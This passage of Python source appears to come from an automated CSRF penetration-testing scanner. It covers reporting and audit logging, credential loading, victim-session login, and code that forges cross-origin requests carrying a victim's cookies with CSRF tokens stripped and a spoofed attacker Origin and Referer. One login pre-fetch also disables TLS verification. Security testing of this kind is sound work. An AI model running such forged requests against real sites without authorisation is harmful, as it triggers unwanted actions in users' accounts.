                "token_rotation":  self.token_rotation,
                "adaptive_delay":  self.adaptive_delay,
                "rate_limit_hits": self._rate_limits,
                "top_techniques":  [(t, o[0], o[1]) for t, o in top],
            }


# ═══════════════════════════════════════════════════════════════════════════════
# §17  PHASE 6 — REPORTING
# ═══════════════════════════════════════════════════════════════════════════════

class FindingDeduplicator:
    """
    Cross-thread dedup by (method, path, technique_family).
    Best-graded variant wins; alternatives stored.
    Mirrors LDAPi's FindingDeduplicator.
    """
    _GRADE_ORDER = {
        VerificationGrade.CONFIRMED.value: 4,
        VerificationGrade.PROBABLE.value:  3,
        VerificationGrade.CANDIDATE.value: 2,
        VerificationGrade.REJECTED.value:  1,
    }
    _FAMILY = {
        FindingType.WEAK_TOKEN_VALIDATION.value:  "token_bypass",
        FindingType.MISSING_CSRF_TOKEN.value:     "token_bypass",
        FindingType.JSON_CSRF_VECTOR.value:        "content_type",
        FindingType.CONTENT_TYPE_BYPASS.value:     "content_type",
        FindingType.WEAK_ORIGIN_CHECK.value:       "origin",
        FindingType.NULL_ORIGIN_ACCEPTED.value:    "origin",
        FindingType.DEFENSE_CORRELATION.value:     "samesite",
    }

    @classmethod
    def _key(cls, f: HandoffFinding) -> str:
        p = urlparse(f.endpoint_url)
        fam = cls._FAMILY.get(f.finding_type, f.finding_type)
        return f"{f.http_method}:{p.netloc.lower()}{p.path.rstrip('/') or '/'}:{fam}"

    @classmethod
    def dedup(cls, findings: List[HandoffFinding]) -> List[HandoffFinding]:
        groups: Dict[str, List[HandoffFinding]] = defaultdict(list)
        for f in findings:
            groups[cls._key(f)].append(f)
        result: List[HandoffFinding] = []
        for _, group in groups.items():
            best = max(group, key=lambda x: (
                cls._GRADE_ORDER.get(x.verification_grade, 0),
                x.reproduction_confidence))
            best.alternative_payloads = [g.technique for g in group if g.technique != best.technique][:5]
            result.append(best)
        _SEV = {"CRITICAL": 4, "HIGH": 3, "MEDIUM": 2, "LOW": 1, "INFO": 0}
        result.sort(key=lambda x: (-_SEV.get(x.severity, 0), -x.reproduction_confidence))
        return result


class ScanSessionLogger:
    """
    NDJSON audit trail with human-readable narrative.
    Every finding, FP filter decision, verification step, replay result logged.
    Mirrors LDAPi's ScanSessionLogger exactly.
    """
    def __init__(self, cfg: ScanConfig):
        self._path = os.path.join(cfg.output_dir, cfg.audit_file)
        os.makedirs(cfg.output_dir, exist_ok=True)
        self._lock = threading.Lock()
        self._seq  = 0

    def _write(self, event: str, data: Dict, narrative: str = "") -> None:
        entry = {"ts": now_iso(), "seq": self._seq, "event": event,
                 "narrative": narrative, **data}
        try:
            with self._lock:
                self._seq += 1
                with open(self._path, "a", encoding="utf-8") as fh:
                    fh.write(json.dumps(entry, default=str) + "\n")
        except Exception as _audit_exc:
            # Fix 13: emit a one-time warning rather than silently losing audit data
            if not getattr(self, "_audit_warned", False):
                object.__setattr__(self, "_audit_warned", True)
                err(f"Audit log write failed ({self._path}): {_audit_exc}")

    def log_phase(self, phase: str, details: Optional[Dict] = None) -> None:
        _N = {
            "intelligence": "Phase 0: Target intelligence, framework detection, protection model.",
            "discovery":    "Phase 1: Crawling for endpoints and forms.",
            "baseline":     "Phase 2: Baseline collection and volatility classification.",
            "detection":    "Phase 3: Tiered technique testing and detection pipeline.",
            "verification": "Phase 4: Three-step verification and FP filtering.",
            "analysis":     "Phase 5: Cross-endpoint correlation and workflow analysis.",
            "reporting":    "Phase 6: Emitting JSON handoff and audit trail.",
        }
        self._write("PHASE_START", {"phase": phase, **(details or {})},
                    narrative=_N.get(phase, f"Starting {phase}."))

    def log_signal(self, url: str, technique: str, detectors: List[str], score: float) -> None:
        self._write("SIGNAL", {"url": url[:80], "technique": technique,
                                "detectors": detectors, "score": round(score, 2)},
                    narrative=f"CSRF signal on {url[:50]} via {technique}. Score={score:.1f}. Detectors={detectors[:3]}.")

    def log_finding(self, f: HandoffFinding) -> None:
        self._write("CSRF_FINDING", {
            "finding_id": f.finding_id, "url": f.endpoint_url,
            "finding_type": f.finding_type, "severity": f.severity,
            "grade": f.verification_grade, "confidence": f.reproduction_confidence,
            "technique": f.technique, "poc": f.curl_poc[:200],
        }, narrative=(
            f"Finding [{f.verification_grade}]: {f.finding_type} on {f.endpoint_url[:50]}. "
            f"Severity={f.severity} Confidence={f.reproduction_confidence}%."))

    def log_fp(self, url: str, technique: str, reason: str) -> None:
        self._write("FP_FILTERED", {"url": url[:80], "technique": technique, "reason": reason[:120]},
                    narrative=f"FP filtered: {technique} on {url[:50]}. Reason: {reason[:80]}.")

    def log_verification(self, url: str, technique: str, grade: str, proof: List[str]) -> None:
        self._write("VERIFICATION", {"url": url[:80], "technique": technique,
                                      "grade": grade, "proof": proof},
                    narrative=f"Verification [{grade}]: {technique} on {url[:50]}. {'; '.join(proof[:2])}")

    def write_footer(self, handoff: ScanHandoff) -> None:
        self._write("SCAN_COMPLETE", {
            "scan_id": handoff.scan_id, "target": handoff.target,
            "duration_s": round(handoff.duration_seconds, 2),
            "total_requests": handoff.total_requests,
            "confirmed": len(handoff.confirmed_findings),
            "probable":  len(handoff.probable_findings),
        }, narrative=(
            f"Scan complete. Target={handoff.target}. "
            f"Duration={round(handoff.duration_seconds,1)}s. "
            f"Requests={handoff.total_requests}. "
            f"Confirmed={len(handoff.confirmed_findings)}."))


class HandoffSerializer:
    """
    Emits structured JSON handoff + optional SARIF.
    Mirrors LDAPi's HandoffSerializer adapted to CSRF output contract.
    """
    def __init__(self, cfg: ScanConfig): self._cfg = cfg

    def _finding_to_dict(self, f: HandoffFinding, idx: int) -> Dict:
        return {
            "id":               f.finding_id,
            "scan_id":          f.scan_id,
            "agent":            f"{TOOL_NAME} v{VERSION}",
            "index":            idx,
            "vulnerability_type": f.finding_type,
            "severity":         f.severity.lower(),
            "confidence":       ("high" if f.reproduction_confidence >= 80 else
                                 "medium" if f.reproduction_confidence >= 50 else "low"),
            "confidence_score": f.reproduction_confidence,
            "verification_grade": f.verification_grade,
            "target_url":       f.endpoint_url,
            "http_method":      f.http_method,
            "parameter":        f.parameter_name,
            "technique":        f.technique,
            "timestamp":        f.timestamp,
            "description":      f.description,
            "evidence":         f.evidence,
            "verification_steps": f.verification_steps,
            "alternative_payloads": f.alternative_payloads,
            "proof_of_concept": f.curl_poc,
            "raw_http_request": f.raw_http_request,
            "remediation":      f.remediation,
            "cvss_vector":      f.cvss_vector,
            "cvss_score":       f.cvss_score,
            "impact_scenario":  f.impact_scenario,
            "attack_chain":     f.attack_chain,
            "retest_steps":     f.retest_steps,
            "detection_signals":f.detection_signals,
            "framework":        f.framework_detected,
            "protection_model": f.protection_model,
            "workflow_context": f.workflow_context,
            "correlation_ids":  f.correlation_ids,
        }

    def _to_sarif(self, doc: Dict) -> Dict:
        rules, results = [], []
        seen: Set[str] = set()
        for f in doc.get("findings", []):
            rule_id = f"CSRF-{f.get('vulnerability_type','CSRF').upper().replace(' ','_')[:30]}"
            if rule_id not in seen:
                seen.add(rule_id)
                rules.append({"id": rule_id,
                               "shortDescription": {"text": f.get("vulnerability_type","CSRF")},
                               "fullDescription":  {"text": f.get("description","")[:200]},
                               "defaultConfiguration": {"level": "error" if f.get("severity") in ("critical","high") else "warning"},
                               "helpUri": "https://owasp.org/www-community/attacks/csrf",
                               "help":    {"text": f.get("remediation","")}})
            results.append({"ruleId": rule_id,
                             "level": "error" if f.get("severity") in ("critical","high") else "warning",
                             "message": {"text": f.get("description","")[:200]},
                             "locations": [{"physicalLocation": {
                                 "artifactLocation": {"uri": urlparse(f.get("target_url","")).path or "/"},
                                 "region": {"startLine": 1}}}],
                             "properties": {"technique": f.get("technique",""),
                                            "confidence": f.get("confidence_score",0)}})
        return {"version":"2.1.0","$schema":"https://schemastore.azurewebsites.net/schemas/json/sarif-2.1.0.json",
                "runs":[{"tool":{"driver":{"name":TOOL_NAME,"version":VERSION,"rules":rules}},"results":results}]}

    def emit(self, handoff: ScanHandoff, all_findings: List[HandoffFinding],
             correlations: List[Dict], cp_summary: Dict, start_time: datetime) -> str:
        os.makedirs(self._cfg.output_dir, exist_ok=True)
        all_dicts = [self._finding_to_dict(f, i+1) for i, f in enumerate(all_findings)]
        _sev = {"critical":0,"high":1,"medium":2,"low":3}
        all_dicts.sort(key=lambda x: _sev.get(x.get("severity","medium"),2))
        duration = (datetime.now(timezone.utc) - start_time).total_seconds()
        doc = {
            "status":         "completed",
            "schema_version": "1.0",
            "scan_metadata": {
                "tool":            f"{TOOL_NAME} v{VERSION}",
                "scan_id":         handoff.scan_id,
                "target":          handoff.target,
                "timestamp_start": handoff.timestamp_start,
                "timestamp_end":   handoff.timestamp_end or now_iso(),
                "duration_seconds":round(duration, 2),
                "total_requests":  handoff.total_requests,
                "budget_mode":     handoff.budget_mode,
            },
            "target_profile": {
                "framework":         handoff.framework_detected,
                "protection_model":  handoff.protection_model,
            },
            "discovery": {
                "endpoints_discovered": handoff.endpoints_discovered,
                "endpoints_scanned":    handoff.endpoints_scanned,
            },
            "summary": {
                "total_findings":  len(all_findings),
                "confirmed":       len(handoff.confirmed_findings),
                "probable":        len(handoff.probable_findings),
                "candidates":      len(handoff.candidate_findings),
                "signals_fired":   handoff.signals_fired,
                "fp_filtered":     handoff.fp_filtered,
                "correlations":    len(correlations),
            },
            "correlations":          correlations,
            "control_plane_summary": cp_summary,
            "findings":              all_dicts,
        }
        fname = self._cfg.findings_file
        out   = os.path.join(self._cfg.output_dir, fname)
        with open(out, "w", encoding="utf-8") as fh:
            json.dump(doc, fh, indent=2, default=str)
        return out


# ═══════════════════════════════════════════════════════════════════════════════
# §18a  ENHANCEMENT — SECURE CREDENTIAL PROVIDER
# ═══════════════════════════════════════════════════════════════════════════════

class SecureCredentialProvider:
    """
    Runtime credential injection for victim-session authentication.
    Credentials are NEVER hardcoded. Supported sources (highest priority first):
      1. CLI --cred-file JSON config
      2. Environment variables  CSRF_USERNAME / CSRF_PASSWORD / CSRF_EMAIL / ...
      3. Encrypted JSON vault file
      4. Interactive masked prompt (last resort; not for CI)
    Values are masked in all log output.
    """

    _ENV_PREFIX = "CSRF_"
    _ENV_KEYS   = ("USERNAME", "PASSWORD", "EMAIL", "API_KEY", "MFA_CODE",
                   "TOKEN", "SESSION_COOKIE")

    @classmethod
    def from_env(cls) -> Dict[str, str]:
        creds: Dict[str, str] = {}
        for key in cls._ENV_KEYS:
            val = os.environ.get(f"{cls._ENV_PREFIX}{key}")
            if val:
                creds[key.lower()] = val
        return creds

    @classmethod
    def from_config_file(cls, path: str) -> Dict[str, str]:
        try:
            with open(path, encoding="utf-8") as f:
                data = json.load(f)
            return data.get("credentials", data)
        except FileNotFoundError:
            err(f"[Credentials] Config file not found: {path!r}")
            return {}
        except json.JSONDecodeError as exc:
            err(f"[Credentials] JSON parse error in {path!r}: {exc}")
            return {}
        except Exception as exc:
            err(f"[Credentials] Load error: {exc}")
            return {}

    @classmethod
    def from_prompt(cls, fields: List[str] = None) -> Dict[str, str]:
        """Interactive prompt — masks password/token fields. For dev use only."""
        fields = fields or ["username", "password"]
        creds: Dict[str, str] = {}
        tprint(color("[Credentials] Interactive prompt (not suitable for CI):", C.BYELLOW))
        for field_name in fields:
            is_secret = any(kw in field_name.lower()
                            for kw in ("password", "pass", "secret", "token", "key"))
            if is_secret:
                val = getpass.getpass(f"  {field_name}: ")
            else:
                val = input(f"  {field_name}: ").strip()
            if val:
                creds[field_name] = val
        return creds

    @classmethod
    def load(cls, cfg: "ScanConfig") -> Dict[str, str]:
        """Auto-detect and load credentials from the best available source."""
        # Priority 1: explicit config file
        if hasattr(cfg, "cred_file") and cfg.cred_file:
            creds = cls.from_config_file(cfg.cred_file)
            if creds:
                info(f"[Credentials] Loaded from file: {list(creds.keys())} "
                     f"({cls._mask_display(creds)})")
                return creds

        # Priority 2: environment variables
        creds = cls.from_env()
        if creds:
            info(f"[Credentials] Loaded from env: {list(creds.keys())} "
                 f"({cls._mask_display(creds)})")
            return creds

        # Priority 3: auth_data already on config (CLI --auth-data)
        if cfg.auth_data:
            info(f"[Credentials] Using --auth-data: {list(cfg.auth_data.keys())}")
            return cfg.auth_data

        vprint("[Credentials] No credentials found — unauthenticated scan only")
        return {}

    @staticmethod
    def _mask_display(creds: Dict[str, str]) -> str:
        masked = {k: ("***" + v[-2:] if len(v) > 2 else "***")
                  for k, v in creds.items()}
        return str(masked)


# ═══════════════════════════════════════════════════════════════════════════════
# §18b  ENHANCEMENT — VICTIM SESSION MANAGER
# ═══════════════════════════════════════════════════════════════════════════════

class VictimSessionManager:
    """
    Manages the dual-role session model:

    VICTIM role  — authenticated session as a real legitimate user, established
                   using client-supplied credentials. Used to build baseline state
                   and understand normal authenticated workflows.

    ATTACKER role — forged cross-origin requests injected with the victim's session
                    cookies. Simulates what a malicious page could silently trigger.

    The victim session is never persisted to disk in clear text. Cookie values are
    held in memory only for the duration of the scan.
    """

    @dataclass
    class WorkflowStep:
        timestamp:        str
        url:              str
        method:           str
        param_names:      List[str]
        response_status:  int
        token_present:    bool
        token_validated:  bool  # did the server reject a bad token?
        samesite_policy:  str

    def __init__(self, cfg: "ScanConfig", client: HTTPClient):
        self._cfg             = cfg
        self._client          = client
        self._victim_cookies: Dict[str, str]  = {}
        self._victim_token:   Optional[str]   = None
        self._victim_user_id: Optional[str]   = None
        self._established     = False
        self._workflow:       List[VictimSessionManager.WorkflowStep] = []
        self._lock            = threading.Lock()

    # ── Victim setup ──────────────────────────────────────────────────────

    def establish(self, credentials: Dict[str, str]) -> bool:
        """Log in as victim, capture session cookies + initial CSRF token."""
        if not self._cfg.auth_url:
            if self._cfg.cookies:
                vprint("[VictimSession] No auth_url but cookies exist — treating as pre-authenticated")
                self._victim_cookies = dict(self._cfg.cookies)
                with self._lock:
                    self._established = True
                return True
            vprint("[VictimSession] No auth_url or credentials — skipping")
            return False

        info(f"[VictimSession] Establishing victim session via {self._cfg.auth_url}")
        try:
            s = requests.Session()
            s.verify = self._cfg.verify_ssl
            if self._cfg.proxy:
                s.proxies = {"http": self._cfg.proxy, "https": self._cfg.proxy}

            # Pre-fetch login page to capture any login-page CSRF token
            pre = s.get(self._cfg.auth_url, timeout=self._cfg.timeout,
                        allow_redirects=True, verify=False)
            pre_ti = _extract_tokens(pre)

            # Build login payload
            login_data = dict(credentials)
            if pre_ti.present and pre_ti.field_name:
                login_data[pre_ti.field_name] = pre_ti.value or ""

            # Submit credentials
            resp = s.post(self._cfg.auth_url, data=login_data,
                          timeout=self._cfg.timeout, allow_redirects=True)

            self._victim_cookies = {c.name: c.value for c in s.cookies}
            if not self._victim_cookies:
                warn("[VictimSession] Login returned no cookies — may have failed")
                return False

            ti = _extract_tokens(resp)
            self._victim_token = ti.value if ti.present else None

            # Attempt to detect user identifier in response body
            uid_m = re.search(
                r'"(?:user_id|userId|uid|sub|id)"\s*:\s*"?(\w[\w\-]{2,})"?',
                resp.text or "", re.I)
            if uid_m:
                self._victim_user_id = uid_m.group(1)

            with self._lock:
                self._established = True

            ok(f"[VictimSession] Established — {len(self._victim_cookies)} cookie(s)  "
               f"token={'present' if self._victim_token else 'absent'}  "
               f"user_id={self._victim_user_id or 'unknown'}")
            return True

        except Exception as exc:
            err(f"[VictimSession] Error: {exc}")
            return False

    # ── Workflow recording ─────────────────────────────────────────────────

    def record_step(self, url: str, method: str, params: List[str],
                    resp_status: int, token_present: bool,
                    token_validated: bool, samesite: str = "") -> None:
        with self._lock:
            self._workflow.append(VictimSessionManager.WorkflowStep(
                timestamp=now_iso(), url=url, method=method,
                param_names=params, response_status=resp_status,
                token_present=token_present, token_validated=token_validated,
                samesite_policy=samesite,
            ))

    def workflow_summary(self) -> List[Dict]:
        with self._lock:
            return [
                {"url": s.url, "method": s.method, "token_present": s.token_present,
                 "token_validated": s.token_validated, "samesite": s.samesite_policy}
                for s in self._workflow
            ]

    # ── Attacker-role forging ──────────────────────────────────────────────

    def forge(self, ep: "Endpoint", data: Dict[str, str],
              technique: str = "direct_forge",
              extra_headers: Optional[Dict] = None) -> Optional[requests.Response]:
        """
        ATTACKER ROLE: forge a cross-origin request using the victim's session cookies.
        Simulates a real CSRF attack — attacker's page, victim's browser cookies.
        The attacker never possesses the CSRF token; it is stripped from data.
        """
        if not self._established:
            return None
        try:
            s = requests.Session()
            s.verify = self._cfg.verify_ssl
            if self._cfg.proxy:
                s.proxies = {"http": self._cfg.proxy, "https": self._cfg.proxy}

            # Inject victim's session cookies (browser sends them automatically)
            for name, val in self._victim_cookies.items():
                s.cookies.set(name, val)

            # Strip CSRF token — attacker does not have it
            clean_data = {k: v for k, v in data.items()
                          if not any(t in k.lower()
                                     for t in ("csrf", "token", "xsrf", "nonce", "_token"))}

            hdrs = {
                "Origin":     self._cfg.attacker_origin,
                "Referer":    self._cfg.attacker_origin + "/evil.html",
                "User-Agent": "Mozilla/5.0 (Attacker-Browser) CSRFAgent-Test",
                **(extra_headers or {}),
            }

            if ep.method.upper() == "POST":
                return s.post(ep.url, data=clean_data, headers=hdrs,
                              timeout=self._cfg.timeout, allow_redirects=True)
            return s.request(ep.method, ep.url, data=clean_data, headers=hdrs,
                             timeout=self._cfg.timeout, allow_redirects=True)
        except Exception as exc:
            vprint(f"[VictimForge] {exc}")
            return None

    # ── State capture ──────────────────────────────────────────────────────

    def capture_state(self, ep: "Endpoint") -> Dict[str, Any]:
        """Authenticated GET as victim — used to measure before/after state."""
        if not self._established:
            return {}
        try:
            s = requests.Session()
            s.verify = self._cfg.verify_ssl
            for n, v in self._victim_cookies.items():
                s.cookies.set(n, v)
            r = s.get(ep.url, timeout=self._cfg.timeout, allow_redirects=True)
            body = r.text or ""
            return {
                "status":    r.status_code,
                "body_hash": _body_hash(body),
                "body_len":  len(body),
                "snippet":   body[:400],
                "has_token": _extract_tokens(r).present,
            }
        except Exception:
            return {}

    @property
    def is_established(self) -> bool:
        return self._established

    @property
    def victim_cookies(self) -> Dict[str, str]:
        with self._lock:
            return dict(self._victim_cookies)

    @property
    def victim_token(self) -> Optional[str]:
        return self._victim_token


# ═══════════════════════════════════════════════════════════════════════════════
# §v3-B  THREE-SESSION ARCHITECTURE (v3.0)
# VICTIM / ATTACKER / OBSERVER — proper cross-origin CSRF simulation.
#
# WHY: The original agent tested CSRF in a single session context, asking
# "can I locally replay this request?" — not the correct CSRF question.
# The correct question is: "can an attacker on evil.com trigger state
# modification using only the victim's cookies?"
#
# This class provides THREE isolated session contexts answering that question
# with observable evidence from an independent OBSERVER.
# ═══════════════════════════════════════════════════════════════════════════════

class ThreeSessionOrchestrator:
    """
    Manages three independent HTTP sessions for forensic CSRF testing.

    VICTIM_SESSION   — Authenticated, full cookies+headers. Used to capture
                       pre- and post-attack state. Never touches attacker paths.

    ATTACKER_SESSION — Holds victim cookies (browser sends them cross-site)
                       but NO Authorization headers (JS cannot inject them).
                       Sets Origin: attacker_origin to simulate cross-site request.

    OBSERVER_SESSION — Independent authenticated session. Used ONLY for state
                       verification. Confirms whether attacker's action actually
                       changed server state—prevents false positives from cached
                       attacker responses.
    """

    @dataclass
    class StateCapture:
        status:         int
        semantic_hash:  str
        body_snippet:   str
        has_token:      bool
        cached:         bool
        captured_at:    str

    @dataclass
    class CrossOriginResult:
        endpoint_url:           str
        method:                 str
        attacker_origin_used:   str
        attacker_status:        int
        request_was_processed:  bool       # server didn't 403/401 the attacker
        state_changed:          bool       # observer confirmed delta
        initial_hash:           str
        final_hash:             str
        initial_state:          "ThreeSessionOrchestrator.StateCapture"
        final_state:            "ThreeSessionOrchestrator.StateCapture"
        semantic_meaning:       Dict[str, Any]
        confidence:             float       # 0.0–1.0
        is_cached_fp:           bool        # response was cached — unreliable result
        evidence_tier:          str         # "T1_AFFIRMATIVE" | "T2_CIRCUMSTANTIAL" | "T3_WEAK"

    def __init__(self, cfg: "ScanConfig", victim_cookies: Dict[str, str]):
        self._cfg            = cfg
        self._victim_cookies = victim_cookies
        self._lock           = threading.Lock()

        self._victim_session   = self._make_session(victim_cookies, role="victim")
        self._attacker_session = self._make_session(
            # Attacker has victim's cookies (browser sends them) but no custom auth headers
            cookies=victim_cookies,
            role="attacker",
            extra_headers={
                "Origin":  cfg.attacker_origin,
                "Referer": cfg.attacker_origin + "/malicious-page.html",
            }
        )
        self._observer_session = self._make_session(victim_cookies, role="observer")

    def _make_session(self, cookies: Dict[str, str], role: str,
                      extra_headers: Dict[str, str] = None) -> requests.Session:
        s = requests.Session()
        s.verify = self._cfg.verify_ssl
        if self._cfg.proxy:
            s.proxies = {"http": self._cfg.proxy, "https": self._cfg.proxy}
        s.headers.update({
            "User-Agent": f"Mozilla/5.0 (CSRFAgent-{role.title()}) AppleWebKit/537.36",
        })
        
        headers_to_add = dict(self._cfg.extra_headers) if hasattr(self._cfg, "extra_headers") else {}
        if extra_headers:
            headers_to_add.update(extra_headers)

        if self._cfg.single_account_mode and role == "attacker":
            keys_to_strip = ["authorization", "x-api-key", "api-key", "token", "apikey"]
            for k in list(headers_to_add.keys()):
                if k.lower() in keys_to_strip:
                    headers_to_add.pop(k, None)
                    
        s.headers.update(headers_to_add)
        for name, val in cookies.items():
            s.cookies.set(name, val)
        return s

    def _capture_state(self, ep: "Endpoint", session: requests.Session,
                       label: str = "") -> "ThreeSessionOrchestrator.StateCapture":
        try:
            r = session.get(ep.url, timeout=self._cfg.timeout, allow_redirects=True)
            body = r.text or ""
            sem_hash = SemanticStateHasher.hash_response(r)
            cached   = SemanticStateHasher.is_response_cached(r)
            has_tok  = _extract_tokens(r).present
            return self.StateCapture(
                status=r.status_code, semantic_hash=sem_hash,
                body_snippet=body[:300], has_token=has_tok,
                cached=cached, captured_at=now_iso(),
            )
        except Exception as exc:
            vprint(f"[3-Session] capture_state error ({label}): {exc}")
            return self.StateCapture(0, "", "", False, False, now_iso())

    def test_cross_origin(self, ep: "Endpoint", payload: Dict[str, str],
                          technique: str = "direct_forge") -> "ThreeSessionOrchestrator.CrossOriginResult":
        """
        THE CORE v3.0 TEST.

        1. OBSERVER captures initial state
        2. ATTACKER sends cross-origin request (no auth headers, has cookies)
        3. OBSERVER captures final state
        4. Semantic hash comparison determines if state actually changed
        5. Cached-response FP check prevents false positives from caches
        """
        url = ep.url

        # Scope Guard
        target_netloc = urllib.parse.urlparse(self._cfg.target).netloc
        ep_netloc = urllib.parse.urlparse(url).netloc
        if ep_netloc and ep_netloc.lower() != target_netloc.lower():
            dummy_state = self.StateCapture(0, "", "", False, False, now_iso())
            return self.CrossOriginResult(
                endpoint_url=url, method=ep.method,
                attacker_origin_used=self._cfg.attacker_origin,
                attacker_status=0,
                request_was_processed=False,
                state_changed=False,
                initial_hash="", final_hash="",
                initial_state=dummy_state, final_state=dummy_state,
                semantic_meaning={}, confidence=0.0, is_cached_fp=False,
                evidence_tier="OUT_OF_SCOPE"
            )

        # T=0: OBSERVER captures initial state
        initial = self._capture_state(ep, self._observer_session, "initial")
        time.sleep(0.3)

        # T=1: ATTACKER sends request — strip CSRF tokens, keep cookies
        clean_payload = {
            k: v for k, v in payload.items()
            if not any(t in k.lower() for t in
                       ("csrf","token","xsrf","nonce","_token","authenticity"))
        }

        attacker_resp = None
        attacker_status = 0
        try:
            if ep.method.upper() == "POST":
                attacker_resp = self._attacker_session.post(
                    url, data=clean_payload,
                    timeout=self._cfg.timeout, allow_redirects=True)
            else:
                attacker_resp = self._attacker_session.request(
                    ep.method, url, data=clean_payload,
                    timeout=self._cfg.timeout, allow_redirects=True)
            attacker_status = attacker_resp.status_code
        except Exception as exc:
            vprint(f"[3-Session] attacker request failed: {exc}")

        # T=2: Allow server to process
        time.sleep(0.5)

        # T=3: OBSERVER re-captures state
        final = self._capture_state(ep, self._observer_session, "final")

        # Determine if state changed (using semantic hashes, not raw bytes)
        state_changed = (
            bool(initial.semantic_hash) and
            bool(final.semantic_hash) and
            initial.semantic_hash != final.semantic_hash
        )

        # Was attacker's request processed? (not rejected by server)
        request_was_processed = attacker_status not in (400, 401, 403, 405, 422)

        # Was response cached? (would make result unreliable)
        is_cached_fp = initial.cached or final.cached

        # Semantic meaning of attacker response
        semantic = {}
        if attacker_resp is not None:
            semantic = SemanticStateHasher.response_semantic_meaning(
                attacker_resp, initial.body_snippet)

        # Confidence & evidence tier calculation
        if state_changed and request_was_processed and not is_cached_fp:
            confidence = 0.95
            tier = "T1_AFFIRMATIVE"
        elif request_was_processed and semantic.get("success") and not is_cached_fp:
            confidence = 0.70
            tier = "T2_CIRCUMSTANTIAL"
        elif state_changed and is_cached_fp:
            confidence = 0.30
            tier = "T3_WEAK_CACHED_FP"
        elif request_was_processed and not semantic.get("rejected"):
            confidence = 0.45
            tier = "T2_CIRCUMSTANTIAL"
        else:
            confidence = 0.05
            tier = "T3_WEAK"

        return self.CrossOriginResult(
            endpoint_url=url, method=ep.method,
            attacker_origin_used=self._cfg.attacker_origin,
            attacker_status=attacker_status,
            request_was_processed=request_was_processed,
            state_changed=state_changed,
            initial_hash=initial.semantic_hash,
            final_hash=final.semantic_hash,
            initial_state=initial, final_state=final,
            semantic_meaning=semantic,
            confidence=confidence,
            is_cached_fp=is_cached_fp,
            evidence_tier=tier,
        )


# ═══════════════════════════════════════════════════════════════════════════════
# §v3-C  TOKEN VALIDATION DEPTH TESTER (v3.0)
# Six behavioural sub-tests that prove token validation is actually enforced.
#
# WHY: The original agent detected token PRESENCE. But a token that exists
# without strict validation is security theater. This class tests the six
# ways that "present token" can be completely worthless.
# ═══════════════════════════════════════════════════════════════════════════════

@dataclass
class TokenDepthResult:
    endpoint_url:       str
    strength_score:     float           # 0.0 (broken) – 1.0 (solid)
    tests:              Dict[str, Dict]  # test_name → {passed, evidence, severity}
    critical_failures:  List[str]        # tests that are mandatory and failed
    vulnerabilities:    List[str]
    overall_verdict:    str              # STRONG | MODERATE | WEAK | BROKEN


class TokenValidationDepthTester:
    """
    v3.0: Six surgical token validation sub-tests.

    Tests ranked by weight (session_binding most critical at 0.30):
      1. session_binding      (0.30) — Can stolen token work in a different session?
      2. enforcement          (0.25) — Can we omit the token entirely?
      3. mutation_tolerance   (0.20) — Can we modify the token and still succeed?
      4. cross_user_reuse     (0.15) — Does token A work when submitted by user B?
      5. expiration           (0.07) — Does the token expire?
      6. entropy              (0.03) — Is the token truly random?

    An endpoint MUST pass tests 1 and 2 (weight 0.55 combined) to be considered
    adequately protected. Failing either is an immediate BROKEN verdict.
    """

    _WEIGHTS = {
        "session_binding":    0.30,
        "enforcement":        0.25,
        "mutation_tolerance": 0.20,
        "cross_user_reuse":   0.15,
        "expiration":         0.07,
        "entropy":            0.03,
    }
    _MANDATORY = {"session_binding", "enforcement"}

    def __init__(self, client: "HTTPClient", cfg: "ScanConfig"):
        self._client = client
        self._cfg    = cfg

    def run(self, ep: "Endpoint", baseline: "CSRFBaseline") -> TokenDepthResult:
        """Run all six tests and return a comprehensive depth result."""
        token_field = (baseline.token_analysis.field_name
                       if baseline.token_analysis else "csrf_token")
        token_val   = (baseline.token_analysis.value
                       if baseline.token_analysis and baseline.token_analysis.present
                       else None)

        tests: Dict[str, Dict] = {}
        tests["session_binding"]    = self._test_session_binding(ep, token_field, token_val)
        tests["enforcement"]        = self._test_enforcement(ep, token_field, baseline)
        tests["mutation_tolerance"] = self._test_mutation(ep, token_field, token_val, baseline)
        tests["cross_user_reuse"]   = self._test_cross_user_reuse(ep, token_field, token_val)
        tests["expiration"]         = self._test_expiration(ep, token_field, token_val)
        tests["entropy"]            = self._test_entropy(token_val)

        # Weighted strength score
        score = sum(
            self._WEIGHTS[name] for name, result in tests.items()
            if result.get("passed") is True
        )

        critical_failures = [
            name for name in self._MANDATORY
            if tests.get(name, {}).get("passed") is False
        ]
        vulnerabilities = [
            name for name, result in tests.items()
            if result.get("passed") is False
        ]

        if critical_failures:
            verdict = "BROKEN"
        elif score >= 0.85:
            verdict = "STRONG"
        elif score >= 0.60:
            verdict = "MODERATE"
        else:
            verdict = "WEAK"

        return TokenDepthResult(
            endpoint_url=ep.url,
            strength_score=round(score, 3),
            tests=tests,
            critical_failures=critical_failures,
            vulnerabilities=vulnerabilities,
            overall_verdict=verdict,
        )

    # ── Sub-test 1: Session Binding ────────────────────────────────────────

    def _test_session_binding(self, ep: "Endpoint", token_field: str,
                              token_val: Optional[str]) -> Dict:
        """Can a token from session A succeed in a completely fresh session B?"""
        if not token_val:
            return {"passed": None, "reason": "no_token_to_test", "severity": "INFO"}
        try:
            fresh = requests.Session()
            fresh.verify = self._cfg.verify_ssl
            if self._cfg.proxy:
                fresh.proxies = {"http": self._cfg.proxy, "https": self._cfg.proxy}

            payload = {p: "test_binding" for p in (ep.params or ["data"])[:4]}
            payload[token_field] = token_val

            r = fresh.post(ep.url, data=payload,
                           timeout=self._cfg.timeout, allow_redirects=False)
            # If fresh session with stolen token succeeds → token not session-bound
            not_bound = r.status_code not in (400, 401, 403, 422)
            return {
                "passed": not not_bound,
                "status_code": r.status_code,
                "severity": "CRITICAL" if not_bound else "PASS",
                "evidence": "Fresh session accepted stolen token" if not_bound else "Correctly rejected",
                "finding_type": FindingType.TOKEN_NOT_SESSION_BOUND.value if not_bound else None,
            }
        except Exception as exc:
            return {"passed": None, "reason": str(exc)[:80], "severity": "INFO"}

    # ── Sub-test 2: Enforcement ────────────────────────────────────────────

    def _test_enforcement(self, ep: "Endpoint", token_field: str,
                          baseline: "CSRFBaseline") -> Dict:
        """Can we omit the token field entirely and still succeed?"""
        if not self._client._budget.acquire_token():
            return {"passed": None, "reason": "budget_exhausted", "severity": "INFO"}
        try:
            payload = {p: "test_enforce" for p in (ep.params or ["data"])[:4]}
            # Intentionally do NOT include token_field
            if token_field in payload:
                del payload[token_field]

            r = self._client.post(ep.url, data=payload,
                                  headers={"Origin": self._cfg.attacker_origin},
                                  pool="token")
            if r is None:
